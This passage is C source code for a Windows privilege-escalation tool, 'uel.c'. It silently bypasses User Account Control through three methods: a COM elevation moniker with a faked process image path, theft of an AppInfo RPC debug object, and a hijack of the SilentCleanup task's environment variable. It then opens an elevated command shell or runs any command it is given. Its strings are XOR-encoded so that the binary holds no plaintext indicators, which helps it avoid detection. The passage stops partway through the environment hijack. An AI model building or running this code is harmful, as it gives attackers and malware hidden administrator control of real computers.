/*
* uel.c - universal elevation: picks one of UACMe methods 34/41/59 based on
*         system info, self-elevates, spawns an elevated cmd child process.
*
* Selection logic:
*   - already elevated        -> spawn cmd directly
*   - not in admin group      -> abort (no UAC bypass can help)
*   - UAC AlwaysNotify (2)    -> method 34 (SilentCleanup env hijack, only compatible one)
*   - default UAC level       -> try 41 (ICMLuaUtil COM, PEB-masqueraded so the
*                                25H2 client-side path check passes silently),
*                                fallback 59 (AppInfo DebugObject), last resort 34
*
*   NOTE: on recent Win11 25H2 (26200.8xxx) a bare elevation-moniker bind
*   triggers an interactive consent prompt. Masquerading our PEB image path as
*   %windir%\explorer.exe (same trick as Akagi's supMasqueradeProcess) restores
*   silent auto-elevation. AlwaysNotify still requires method 34.
*
* All sensitive strings are XOR-0x5A encoded at compile time, decoded on stack
* at runtime. No plaintext IoC strings in the binary.
*
* usage: uel.exe [-m 34|41|59] ["command"]
*   no command -> interactive elevated cmd window
*   command    -> cmd.exe /c <command> at high IL
*/
#include <windows.h>
#include <objbase.h>
#include <winternl.h>
#include <stdio.h>
#include <initguid.h>
#include <taskschd.h>
#include "appinfo64.h"

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "uuid.lib")

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#endif

/* taskschd.h only declares these; SDK uuid.lib does not carry them */
EXTERN_C const CLSID CLSID_TaskScheduler =
{ 0x0F87369F, 0xA4E5, 0x4CFC, { 0xBD, 0x3E, 0x73, 0xE6, 0x15, 0x45, 0x72, 0xDD } };
EXTERN_C const IID IID_ITaskService =
{ 0x2FABA4C7, 0x4DA9, 0x4013, { 0x96, 0x97, 0x20, 0xCC, 0x3F, 0xD4, 0x0F, 0x85 } };

/* required by MIDL-generated RPC stubs */
void __RPC_FAR *__RPC_USER MIDL_user_allocate(size_t size)
{
    return HeapAlloc(GetProcessHeap(), 0, size);
}

void __RPC_USER MIDL_user_free(void __RPC_FAR *ptr)
{
    HeapFree(GetProcessHeap(), 0, ptr);
}

/* ================= encoded string table (XOR 0x5A, ASCII sources) ================= */

static const unsigned char s_moniker[] = {0x1f,0x36,0x3f,0x2c,0x3b,0x2e,0x33,0x35,0x34,0x60,0x1b,0x3e,0x37,0x33,0x34,0x33,0x29,0x2e,0x28,0x3b,0x2e,0x35,0x28,0x7b,0x34,0x3f,0x2d,0x60,0x21,0x69,0x1f,0x6f,0x1c,0x19,0x6d,0x1c,0x63,0x77,0x63,0x1b,0x6f,0x6b,0x77,0x6e,0x69,0x6c,0x6d,0x77,0x63,0x6a,0x6c,0x69,0x77,0x1b,0x6b,0x68,0x6a,0x68,0x6e,0x6e,0x1c,0x18,0x1f,0x19,0x6d,0x27}; /* len=66 */
#define S_MONIKER_LEN 66
static const unsigned char s_cmdexe[] = {0x39,0x37,0x3e,0x74,0x3f,0x22,0x3f}; /* len=7 */
#define S_CMDEXE_LEN 7
static const unsigned char s_cmdparams[] = {0x75,0x39,0x7a}; /* len=3 */
#define S_CMDPARAMS_LEN 3
static const unsigned char s_startcmd[] = {0x29,0x2e,0x3b,0x28,0x2e,0x7a,0x39,0x37,0x3e}; /* len=9 */
#define S_STARTCMD_LEN 9
static const unsigned char s_windirvar[] = {0x2d,0x33,0x34,0x3e,0x33,0x28}; /* len=6 */
#define S_WINDIRVAR_LEN 6
static const unsigned char s_envkey[] = {0x1f,0x34,0x2c,0x33,0x28,0x35,0x34,0x37,0x3f,0x34,0x2e}; /* len=11 */
#define S_ENVKEY_LEN 11
static const unsigned char s_polkey[] = {0x09,0x15,0x1c,0x0e,0x0d,0x1b,0x08,0x1f,0x06,0x17,0x33,0x39,0x28,0x35,0x29,0x35,0x3c,0x2e,0x06,0x0d,0x33,0x34,0x3e,0x35,0x2d,0x29,0x06,0x19,0x2f,0x28,0x28,0x3f,0x34,0x2e,0x0c,0x3f,0x28,0x29,0x33,0x35,0x34,0x06,0x0a,0x35,0x36,0x33,0x39,0x33,0x3f,0x29,0x06,0x09,0x23,0x29,0x2e,0x3f,0x37}; /* len=57 */
#define S_POLKEY_LEN 57
static const unsigned char s_consent[] = {0x19,0x35,0x34,0x29,0x3f,0x34,0x2e,0x0a,0x28,0x35,0x37,0x2a,0x2e,0x18,0x3f,0x32,0x3b,0x2c,0x33,0x35,0x28,0x1b,0x3e,0x37,0x33,0x34}; /* len=26 */
#define S_CONSENT_LEN 26
static const unsigned char s_enablelua[] = {0x1f,0x34,0x3b,0x38,0x36,0x3f,0x16,0x0f,0x1b}; /* len=9 */
#define S_ENABLELUA_LEN 9
static const unsigned char s_taskfolder[] = {0x06,0x17,0x33,0x39,0x28,0x35,0x29,0x35,0x3c,0x2e,0x06,0x0d,0x33,0x34,0x3e,0x35,0x2d,0x29,0x06,0x1e,0x33,0x29,0x31,0x19,0x36,0x3f,0x3b,0x34,0x2f,0x2a,0x06}; /* len=31 */
#define S_TASKFOLDER_LEN 30 /* trailing backslash rejected by GetFolder (0x8007007b) */
static const unsigned char s_taskname[] = {0x09,0x33,0x36,0x3f,0x34,0x2e,0x19,0x36,0x3f,0x3b,0x34,0x2f,0x2a}; /* len=13 */
#define S_TASKNAME_LEN 13
static const unsigned char s_rpcuuid[] = {0x68,0x6a,0x6b,0x3f,0x3c,0x63,0x63,0x3b,0x77,0x6d,0x3c,0x3b,0x6a,0x77,0x6e,0x6e,0x6e,0x39,0x77,0x63,0x69,0x63,0x63,0x77,0x6b,0x63,0x38,0x3b,0x62,0x6e,0x3c,0x6b,0x68,0x3b,0x6b,0x3b}; /* len=36 */
#define S_RPCUUID_LEN 36
static const unsigned char s_desktop[] = {0x0d,0x33,0x34,0x09,0x2e,0x3b,0x6a,0x06,0x1e,0x3f,0x3c,0x3b,0x2f,0x36,0x2e}; /* len=15 */
#define S_DESKTOP_LEN 15
static const unsigned char s_winver[] = {0x2d,0x33,0x34,0x2c,0x3f,0x28,0x74,0x3f,0x22,0x3f}; /* len=10 */
#define S_WINVER_LEN 10
static const unsigned char s_compdef[] = {0x39,0x35,0x37,0x2a,0x2f,0x2e,0x3f,0x28,0x3e,0x3f,0x3c,0x3b,0x2f,0x36,0x2e,0x29,0x74,0x3f,0x22,0x3f}; /* len=20 */
#define S_COMPDEF_LEN 20
static const unsigned char s_ntdll[] = {0x34,0x2e,0x3e,0x36,0x36,0x74,0x3e,0x36,0x36}; /* len=9 */
#define S_NTDLL_LEN 9
static const unsigned char s_ntqip[] = {0x14,0x2e,0x0b,0x2f,0x3f,0x28,0x23,0x13,0x34,0x3c,0x35,0x28,0x37,0x3b,0x2e,0x33,0x35,0x34,0x0a,0x28,0x35,0x39,0x3f,0x29,0x29}; /* len=25 */
#define S_NTQIP_LEN 25
static const unsigned char s_ntrpd[] = {0x14,0x2e,0x08,0x3f,0x37,0x35,0x2c,0x3f,0x0a,0x28,0x35,0x39,0x3f,0x29,0x29,0x1e,0x3f,0x38,0x2f,0x3d}; /* len=20 */
#define S_NTRPD_LEN 20
static const unsigned char s_ntdo[] = {0x14,0x2e,0x1e,0x2f,0x2a,0x36,0x33,0x39,0x3b,0x2e,0x3f,0x15,0x38,0x30,0x3f,0x39,0x2e}; /* len=17 */
#define S_NTDO_LEN 17
static const unsigned char s_dbgui[] = {0x1e,0x38,0x3d,0x0f,0x33,0x09,0x3f,0x2e,0x0e,0x32,0x28,0x3f,0x3b,0x3e,0x1e,0x3f,0x38,0x2f,0x3d,0x15,0x38,0x30,0x3f,0x39,0x2e}; /* len=25 */
#define S_DBGUI_LEN 25
static const unsigned char s_rtlver[] = {0x08,0x2e,0x36,0x1d,0x3f,0x2e,0x0c,0x3f,0x28,0x29,0x33,0x35,0x34}; /* len=13 */
#define S_RTLVER_LEN 13
static const unsigned char s_ncalrpc[] = {0x34,0x39,0x3b,0x36,0x28,0x2a,0x39}; /* len=7 */
#define S_NCALRPC_LEN 7
static const unsigned char s_explorer[] = {0x3f,0x22,0x2a,0x36,0x35,0x28,0x3f,0x28,0x74,0x3f,0x22,0x3f}; /* len=12 */
#define S_EXPLORER_LEN 12
static const unsigned char s_explorerpath[] = {0x06,0x3f,0x22,0x2a,0x36,0x35,0x28,0x3f,0x28,0x74,0x3f,0x22,0x3f}; /* len=13 */
#define S_EXPLORERPATH_LEN 13

#define XK 0x5A

static void decw(WCHAR *dst, const unsigned char *enc, int len)
{
    int i;
    for (i = 0; i < len; i++)
        dst[i] = (WCHAR)(enc[i] ^ XK);
    dst[len] = 0;
}

static void deca(char *dst, const unsigned char *enc, int len)
{
    int i;
    for (i = 0; i < len; i++)
        dst[i] = (char)(enc[i] ^ XK);
    dst[len] = 0;
}

/* ================= ntdll dynamic resolution ================= */

#define ProcessDebugObjectHandleValue ((ULONG)30)

typedef NTSTATUS(NTAPI *pfnNtQueryInformationProcess)(
    HANDLE ProcessHandle, ULONG ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength, PULONG ReturnLength);
typedef NTSTATUS(NTAPI *pfnNtRemoveProcessDebug)(HANDLE ProcessHandle, HANDLE DebugObjectHandle);
typedef NTSTATUS(NTAPI *pfnNtDuplicateObject)(
    HANDLE SourceProcessHandle, HANDLE SourceHandle, HANDLE TargetProcessHandle,
    PHANDLE TargetHandle, ACCESS_MASK DesiredAccess, ULONG HandleAttributes, ULONG Options);
typedef NTSTATUS(NTAPI *pfnDbgUiSetThreadDebugObject)(HANDLE DebugObject);
typedef NTSTATUS(NTAPI *pfnRtlGetVersion)(PRTL_OSVERSIONINFOEXW lpVersionInformation);

static pfnNtQueryInformationProcess pNtQueryInformationProcess;
static pfnNtRemoveProcessDebug      pNtRemoveProcessDebug;
static pfnNtDuplicateObject         pNtDuplicateObject;
static pfnDbgUiSetThreadDebugObject pDbgUiSetThreadDebugObject;
static pfnRtlGetVersion             pRtlGetVersion;

static BOOL ResolveNtApi(VOID)
{
    char szNtdll[16], n1[32], n2[24], n3[24], n4[32], n5[16];
    HMODULE hNtdll;

    deca(szNtdll, s_ntdll, S_NTDLL_LEN);
    hNtdll = GetModuleHandleA(szNtdll);
    if (hNtdll == NULL)
        return FALSE;

    deca(n1, s_ntqip, S_NTQIP_LEN);
    deca(n2, s_ntrpd, S_NTRPD_LEN);
    deca(n3, s_ntdo, S_NTDO_LEN);
    deca(n4, s_dbgui, S_DBGUI_LEN);
    deca(n5, s_rtlver, S_RTLVER_LEN);

    pNtQueryInformationProcess = (pfnNtQueryInformationProcess)GetProcAddress(hNtdll, n1);
    pNtRemoveProcessDebug = (pfnNtRemoveProcessDebug)GetProcAddress(hNtdll, n2);
    pNtDuplicateObject = (pfnNtDuplicateObject)GetProcAddress(hNtdll, n3);
    pDbgUiSetThreadDebugObject = (pfnDbgUiSetThreadDebugObject)GetProcAddress(hNtdll, n4);
    pRtlGetVersion = (pfnRtlGetVersion)GetProcAddress(hNtdll, n5);

    RtlSecureZeroMemory(n1, sizeof(n1));
    RtlSecureZeroMemory(n2, sizeof(n2));
    RtlSecureZeroMemory(n3, sizeof(n3));
    RtlSecureZeroMemory(n4, sizeof(n4));

    return (pNtQueryInformationProcess && pNtRemoveProcessDebug &&
        pNtDuplicateObject && pDbgUiSetThreadDebugObject && pRtlGetVersion);
}

/* ================= method 41: ICMLuaUtil auto-elevated COM ================= */

static const IID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

typedef struct ICMLuaUtil ICMLuaUtil;
typedef struct ICMLuaUtilVtbl {
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(ICMLuaUtil *This, REFIID riid, void **ppvObject);
    ULONG(STDMETHODCALLTYPE *AddRef)(ICMLuaUtil *This);
    ULONG(STDMETHODCALLTYPE *Release)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(
        ICMLuaUtil *This, LPCWSTR lpFile, LPCWSTR lpParameters,
        LPCWSTR lpDirectory, ULONG fMask, ULONG nShow);
} ICMLuaUtilVtbl;
struct ICMLuaUtil { ICMLuaUtilVtbl *lpVtbl; };

/* ---- PEB path masquerade (Akagi supMasqueradeProcess equivalent) ----
   Fakes our image path to a system32 binary so the client-side check
   AiCheckSecureApplicationDirectory passes silently on 25H2+. */

typedef struct _MY_LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} MY_LDR_ENTRY, *PMY_LDR_ENTRY;

typedef struct _MY_PEB_LDR_DATA {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} MY_PEB_LDR_DATA, *PMY_PEB_LDR_DATA;

typedef struct _MY_PEB {
    UCHAR Reserved1[2];
    UCHAR BeingDebugged;
    UCHAR Reserved2;
    UCHAR Reserved3[4];
    HANDLE Mutant;
    PVOID ImageBaseAddress;
    PMY_PEB_LDR_DATA Ldr;
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters;
} MY_PEB, *PMY_PEB;

static UNICODE_STRING g_svImagePath, g_svCmdLine, g_svFullDll, g_svBaseDll;
static PMY_LDR_ENTRY g_svLdrEntry = NULL;
static BOOL g_Masqueraded = FALSE;
static WCHAR g_FakePath[MAX_PATH * 2];  /* UNICODE_STRING targets, must outlive masquerade */
static WCHAR g_FakeName[16];

static VOID MasqueradeProcessImage(VOID)
{
    PMY_PEB peb = (PMY_PEB)NtCurrentTeb()->ProcessEnvironmentBlock;
    WCHAR szSuffix[20];
    PLIST_ENTRY head, entry;
    int len;

    decw(g_FakeName, s_explorer, S_EXPLORER_LEN);
    decw(szSuffix, s_explorerpath, S_EXPLORERPATH_LEN);
    GetWindowsDirectoryW(g_FakePath, MAX_PATH);
    len = (int)wcslen(g_FakePath);
    _snwprintf(g_FakePath + len, RTL_NUMBER_OF(g_FakePath) - len, L"%s", szSuffix);
    RtlSecureZeroMemory(szSuffix, sizeof(szSuffix));

    g_svImagePath = peb->ProcessParameters->ImagePathName;
    g_svCmdLine = peb->ProcessParameters->CommandLine;
    RtlInitUnicodeString(&peb->ProcessParameters->ImagePathName, g_FakePath);
    RtlInitUnicodeString(&peb->ProcessParameters->CommandLine, g_FakeName);

    if (peb->Ldr) {
        head = &peb->Ldr->InLoadOrderModuleList;
        for (entry = head->Flink; entry != head; entry = entry->Flink) {
            PMY_LDR_ENTRY e = CONTAINING_RECORD(entry, MY_LDR_ENTRY, InLoadOrderLinks);
            if (e->DllBase == peb->ImageBaseAddress) {
                g_svLdrEntry = e;
                g_svFullDll = e->FullDllName;
                g_svBaseDll = e->BaseDllName;
                RtlInitUnicodeString(&e->FullDllName, g_FakePath);
                RtlInitUnicodeString(&e->BaseDllName, g_FakeName);
                break;
            }
        }
    }
    g_Masqueraded = TRUE;
}

static VOID RestoreProcessImage(VOID)
{
    PMY_PEB peb;
    if (!g_Masqueraded)
        return;
    peb = (PMY_PEB)NtCurrentTeb()->ProcessEnvironmentBlock;
    peb->ProcessParameters->ImagePathName = g_svImagePath;
    peb->ProcessParameters->CommandLine = g_svCmdLine;
    if (g_svLdrEntry) {
        g_svLdrEntry->FullDllName = g_svFullDll;
        g_svLdrEntry->BaseDllName = g_svBaseDll;
    }
    g_Masqueraded = FALSE;
}

static BOOL TryMethod41(LPCWSTR lpFile, LPCWSTR lpParams)
{
    HRESULT hr;
    BIND_OPTS3 bop;
    ICMLuaUtil *util = NULL;
    WCHAR szMoniker[80];

    decw(szMoniker, s_moniker, S_MONIKER_LEN);

    RtlSecureZeroMemory(&bop, sizeof(bop));
    bop.cbStruct = sizeof(bop);
    bop.dwClassContext = CLSCTX_LOCAL_SERVER;

    MasqueradeProcessImage();
    hr = CoGetObject(szMoniker, (BIND_OPTS*)&bop, &IID_ICMLuaUtil, (void**)&util);
    RtlSecureZeroMemory(szMoniker, sizeof(szMoniker));

    if (FAILED(hr) || util == NULL) {
        RestoreProcessImage();
        wprintf(L"    [-] m41 bind failed: 0x%lx\n", hr);
        return FALSE;
    }

    hr = util->lpVtbl->ShellExec(util, lpFile, lpParams, NULL, 0, SW_SHOW);
    util->lpVtbl->Release(util);
    RestoreProcessImage();

    if (SUCCEEDED(hr)) {
        wprintf(L"    [+] m41 ShellExec ok\n");
        return TRUE;
    }

    wprintf(L"    [-] m41 ShellExec failed: 0x%lx\n", hr);
    return FALSE;
}

/* ================= method 59: AppInfo RPC + DebugObject ================= */

static RPC_STATUS CreateAppInfoBinding(RPC_BINDING_HANDLE *BindingHandle)
{
    RPC_STATUS status;
    RPC_SECURITY_QOS_V3 sqos;
    RPC_WSTR stringBinding = NULL;
    RPC_BINDING_HANDLE binding = NULL;
    PSID localSystemSid = NULL;
    DWORD cbSid = SECURITY_MAX_SID_SIZE;
    WCHAR szUuid[40], szProto[12];

    *BindingHandle = NULL;
    RtlSecureZeroMemory(&sqos, sizeof(sqos));

    decw(szUuid, s_rpcuuid, S_RPCUUID_LEN);
    decw(szProto, s_ncalrpc, S_NCALRPC_LEN);
    status = RpcStringBindingComposeW(szUuid, szProto, NULL, NULL, NULL, &stringBinding);
    RtlSecureZeroMemory(szUuid, sizeof(szUuid));
    RtlSecureZeroMemory(szProto, sizeof(szProto));
    if (status != RPC_S_OK)
        return status;

    status = RpcBindingFromStringBindingW(stringBinding, &binding);
    RpcStringFreeW(&stringBinding);
    if (status != RPC_S_OK)
        return status;

    localSystemSid = LocalAlloc(LPTR, cbSid);
    if (localSystemSid == NULL) {
        RpcBindingFree(&binding);
        return RPC_S_OUT_OF_MEMORY;
    }

    if (CreateWellKnownSid(WinLocalSystemSid, NULL, localSystemSid, &cbSid)) {
        sqos.Version = 3;
        sqos.ImpersonationType = RPC_C_IMP_LEVEL_IMPERSONATE;
        sqos.Capabilities = RPC_C_QOS_CAPABILITIES_MUTUAL_AUTH;
        sqos.IdentityTracking = 0;
        sqos.Sid = localSystemSid;

        status = RpcBindingSetAuthInfoExW(binding, NULL,
            RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_AUTHN_WINNT,
            0, 0, (RPC_SECURITY_QOS*)&sqos);
    }
    else {
        status = GetLastError();
    }

    LocalFree(localSystemSid);

    if (status == RPC_S_OK)
        *BindingHandle = binding;
    else
        RpcBindingFree(&binding);

    return status;
}

static BOOL LaunchAdminProcess(
    LPWSTR ExecutablePath, DWORD StartFlags, DWORD CreationFlags,
    LPWSTR CurrentDirectory, PROCESS_INFORMATION *ProcessInformation)
{
    BOOL bResult = FALSE;
    RPC_BINDING_HANDLE rpcHandle = NULL;
    RPC_ASYNC_STATE asyncState;
    APP_PROCESS_INFORMATION procInfo;
    APP_STARTUP_INFO appStartup;
    RPC_STATUS status;
    VOID *reply = NULL;
    LONG elevationType = 0;
    WCHAR szDesktop[20];

    ProcessInformation->hProcess = NULL;
    ProcessInformation->hThread = NULL;
    ProcessInformation->dwProcessId = 0;
    ProcessInformation->dwThreadId = 0;

    RtlSecureZeroMemory(&procInfo, sizeof(procInfo));
    RtlSecureZeroMemory(&appStartup, sizeof(appStartup));
    appStartup.dwFlags = STARTF_USESHOWWINDOW;
    appStartup.wShowWindow = SW_HIDE;

    RtlSecureZeroMemory(&asyncState, sizeof(asyncState));
    decw(szDesktop, s_desktop, S_DESKTOP_LEN);

    if (CreateAppInfoBinding(&rpcHandle) != RPC_S_OK)
        return FALSE;

    status = RpcAsyncInitializeHandle(&asyncState, sizeof(RPC_ASYNC_STATE));
    if (status == RPC_S_OK) {
        asyncState.NotificationType = RpcNotificationTypeEvent;
        asyncState.u.hEvent = CreateEvent(NULL, FALSE, FALSE, NULL);
        if (asyncState.u.hEvent == NULL)
            status = GetLastError();
    }

    if (status == RPC_S_OK) {
        __try {
            RAiLaunchAdminProcess(&asyncState, rpcHandle,
                ExecutablePath, ExecutablePath,
                StartFlags, CreationFlags,
                CurrentDirectory, szDesktop,
                &appStartup, 0, INFINITE,
                &procInfo, &elevationType);

            if (WaitForSingleObject(asyncState.u.hEvent, INFINITE) == WAIT_FAILED)
                RpcRaiseException((DWORD)-1);

            status = RpcAsyncCompleteCall(&asyncState, &reply);
            if (status == 0 && reply == NULL) {
                ProcessInformation->hProcess = (HANDLE)procInfo.ProcessHandle;
                ProcessInformation->hThread = (HANDLE)procInfo.ThreadHandle;
                ProcessInformation->dwProcessId = (DWORD)procInfo.ProcessId;
                ProcessInformation->dwThreadId = (DWORD)procInfo.ThreadId;
                bResult = TRUE;
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            bResult = FALSE;
        }

        if (asyncState.u.hEvent)
            CloseHandle(asyncState.u.hEvent);
    }

    RtlSecureZeroMemory(szDesktop, sizeof(szDesktop));
    RpcBindingFree(&rpcHandle);
    return bResult;
}

static BOOL CreateProcessFromParent(HANDLE ParentProcess, LPWSTR CommandLine)
{
    BOOL bResult = FALSE;
    SIZE_T size = 0;
    STARTUPINFOEXW si;
    PROCESS_INFORMATION pi;

    RtlSecureZeroMemory(&si, sizeof(si));
    RtlSecureZeroMemory(&pi, sizeof(pi));
    si.StartupInfo.cb = sizeof(STARTUPINFOEXW);

    InitializeProcThreadAttributeList(NULL, 1, 0, &size);
    si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
    if (si.lpAttributeList == NULL)
        return FALSE;

    if (InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size)) {
        if (UpdateProcThreadAttribute(si.lpAttributeList, 0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            &ParentProcess, sizeof(HANDLE), NULL, NULL))
        {
            si.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
            si.StartupInfo.wShowWindow = SW_SHOW;

            bResult = CreateProcessW(NULL, CommandLine, NULL, NULL, FALSE,
                CREATE_UNICODE_ENVIRONMENT | EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                NULL, NULL, (LPSTARTUPINFOW)&si, &pi);

            if (bResult) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            }
        }
        DeleteProcThreadAttributeList(si.lpAttributeList);
    }

    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    return bResult;
}

static BOOL TryMethod59(LPWSTR PayloadCmdLine)
{
    NTSTATUS status;
    HANDLE dbgHandle = NULL, dbgProcessHandle = NULL, dupHandle = NULL;
    BOOL debugObjectSet = FALSE, bElevatedSpawned = FALSE, bResult = FALSE;
    PROCESS_INFORMATION procInfo;
    DEBUG_EVENT dbgEvent;
    WCHAR szSystemDir[MAX_PATH];
    WCHAR szVictim[MAX_PATH * 2];
    WCHAR szName[32];

    GetSystemDirectoryW(szSystemDir, MAX_PATH);
    RtlSecureZeroMemory(&procInfo, sizeof(procInfo));

    do {
        /* step 1: steal debug object from non-elevated victim */
        decw(szName, s_winver, S_WINVER_LEN);
        _snwprintf(szVictim, RTL_NUMBER_OF(szVictim), L"%s\\%s", szSystemDir, szName);

        if (!LaunchAdminProcess(szVictim, 0,
            CREATE_UNICODE_ENVIRONMENT | DEBUG_PROCESS, szSystemDir, &procInfo))
        {
            wprintf(L"    [-] m59 step1 launch failed\n");
            break;
        }

        status = pNtQueryInformationProcess(procInfo.hProcess,
            ProcessDebugObjectHandleValue, &dbgHandle, sizeof(HANDLE), NULL);
        if (!NT_SUCCESS(status)) {
            wprintf(L"    [-] m59 step1 debug query failed 0x%lx\n", status);
            TerminateProcess(procInfo.hProcess, 0);
            CloseHandle(procInfo.hThread);
            CloseHandle(procInfo.hProcess);
            break;
        }

        pNtRemoveProcessDebug(procInfo.hProcess, dbgHandle);
        TerminateProcess(procInfo.hProcess, 0);
        CloseHandle(procInfo.hThread);
        CloseHandle(procInfo.hProcess);
        procInfo.hProcess = NULL;
        procInfo.hThread = NULL;

        /* step 2: elevated victim attaches to our debug object */
        decw(szName, s_compdef, S_COMPDEF_LEN);
        _snwprintf(szVictim, RTL_NUMBER_OF(szVictim), L"%s\\%s", szSystemDir, szName);

        RtlSecureZeroMemory(&procInfo, sizeof(procInfo));
        RtlSecureZeroMemory(&dbgEvent, sizeof(dbgEvent));

        if (!LaunchAdminProcess(szVictim, 1,
            CREATE_UNICODE_ENVIRONMENT | DEBUG_PROCESS, szSystemDir, &procInfo))
        {
            wprintf(L"    [-] m59 step2 launch failed\n");
            break;
        }
        bElevatedSpawned = TRUE;

        pDbgUiSetThreadDebugObject(dbgHandle);
        debugObjectSet = TRUE;

        /* step 3: grab full access handle from debug event */
        while (WaitForDebugEvent(&dbgEvent, INFINITE)) {
            if (dbgEvent.dwDebugEventCode == CREATE_PROCESS_DEBUG_EVENT) {
                dbgProcessHandle = dbgEvent.u.CreateProcessInfo.hProcess;
                break;
            }
            ContinueDebugEvent(dbgEvent.dwProcessId, dbgEvent.dwThreadId, DBG_CONTINUE);
        }

        if (dbgProcessHandle == NULL) {
            wprintf(L"    [-] m59 step3 no debug event\n");
            break;
        }

        status = pNtDuplicateObject(dbgProcessHandle,
            GetCurrentProcess(), GetCurrentProcess(),
            &dupHandle, PROCESS_ALL_ACCESS, 0, 0);
        if (!NT_SUCCESS(status)) {
            wprintf(L"    [-] m59 step3 dup failed 0x%lx\n", status);
            break;
        }

        /* step 4: spawn payload as child of elevated process */
        if (!CreateProcessFromParent(dupHandle, PayloadCmdLine)) {
            wprintf(L"    [-] m59 step4 spawn failed %lu\n", GetLastError());
            break;
        }

        /* grace period: PPID child needs the vessel alive during init */
        Sleep(3000);
        wprintf(L"    [+] m59 payload launched\n");
        bResult = TRUE;

    } while (FALSE);

    if (debugObjectSet)
        pDbgUiSetThreadDebugObject(NULL);
    if (dbgHandle)
        CloseHandle(dbgHandle);
    if (dupHandle)
        CloseHandle(dupHandle);
    if (bElevatedSpawned) {
        if (procInfo.hProcess) {
            TerminateProcess(procInfo.hProcess, 0);
            CloseHandle(procInfo.hProcess);
        }
        if (procInfo.hThread)
            CloseHandle(procInfo.hThread);
    }

    RtlSecureZeroMemory(szVictim, sizeof(szVictim));
    RtlSecureZeroMemory(szName, sizeof(szName));
    return bResult;
}

/* ================= method 34: SilentCleanup environment hijack ================= */

static void BroadcastEnvironmentChange(LPCWSTR lpEnvName)
{
    DWORD_PTR result = 0;
    SendMessageTimeoutW(HWND_BROADCAST, WM_SETTINGCHANGE, 0,
        (LPARAM)lpEnvName, SMTO_ABORTIFHUNG, 2000, &result);
}

/*
* Poison HKCU\Environment\windir so the elevated SilentCleanup task engine
* resolves cleanmgr.exe through our command string instead, then trigger the
* task through Task Scheduler COM (RunEx with TASK_RUN_IGNORE_CONSTRAINTS).
*/
static BOOL TryMethod34(LPCWSTR lpPayloadCommand)
{
    BOOL bResult = FALSE, fEnvSet = FALSE, fHadOrig = FALSE;
    HKEY hEnv = NULL;
    HRESULT hr;
    WCHAR szSystemDir[MAX_PATH];
    WCHAR szPoison[MAX_PATH * 4];
    WCHAR szOrig[MAX_PATH * 4];
    WCHAR szKey[16], szValue[8], szTaskFolder[40], szTaskName[16], szStartCmd[16], szCmdExe[12];
    DWORD cbOrig = sizeof(szOrig), dwType = 0;

    ITaskService *svc = NULL;
    ITaskFolder *folder = NULL;
    IRegisteredTask *task = NULL;
    IRunningTask *running = NULL;
    BSTR bFolder = NULL, bName = NULL, bUser = NULL;

    GetSystemDirectoryW(szSystemDir, MAX_PATH);

    decw(szKey, s_envkey, S_ENVKEY_LEN);
    decw(szValue, s_windirvar, S_WINDIRVAR_LEN);
    decw(szTaskFolder, s_taskfolder, S_TASKFOLDER_LEN);
    decw(szTaskName, s_taskname, S_TASKNAME_LEN);

    if (lpPayloadCommand == NULL) {
        decw(szStartCmd, s_startcmd, S_STARTCMD_LEN);
        lpPayloadCommand = szStartCmd;
    }

    /* <sysdir>\cmd.exe" /c <payload> & REM  -> engine appends "\system32\cleanmgr.exe ..." after it */
    decw(szCmdExe, s_cmdexe, S_CMDEXE_LEN);
    _snwprintf(szPoison, RTL_NUMBER_OF(szPoison), L"%s\\%s\" /c %s & REM ",
        szSystemDir, szCmdExe, lpPayloadCommand);

    do {
        if (RegOpenKeyExW(HKEY_CURRENT_USER, szKey, 0,
            KEY_READ | KEY_SET_VALUE, &hEnv) != ERROR_SUCCESS)
        {
            wprintf(L"    [-] m34 env key open failed\n");
            break;
        }

        if (RegQueryValueExW(hEnv, szValue, NULL, &dwType,
            (LPBYTE)szOrig, &cbOrig) == ERROR_SUCCESS)
        {
            fHadOrig = TRUE;
        }

        if (RegSetValueExW(hEnv, szValue, 0, REG_SZ, (const BYTE*)szPoison,
            ((DWORD)wcslen(szPoison) + 1) * sizeof(WCHAR)) != ERROR_SUCCESS)
        {
            wprintf(L"    [-] m34 env set failed\n");
            break;
        }
        fEnvSet = TRUE;

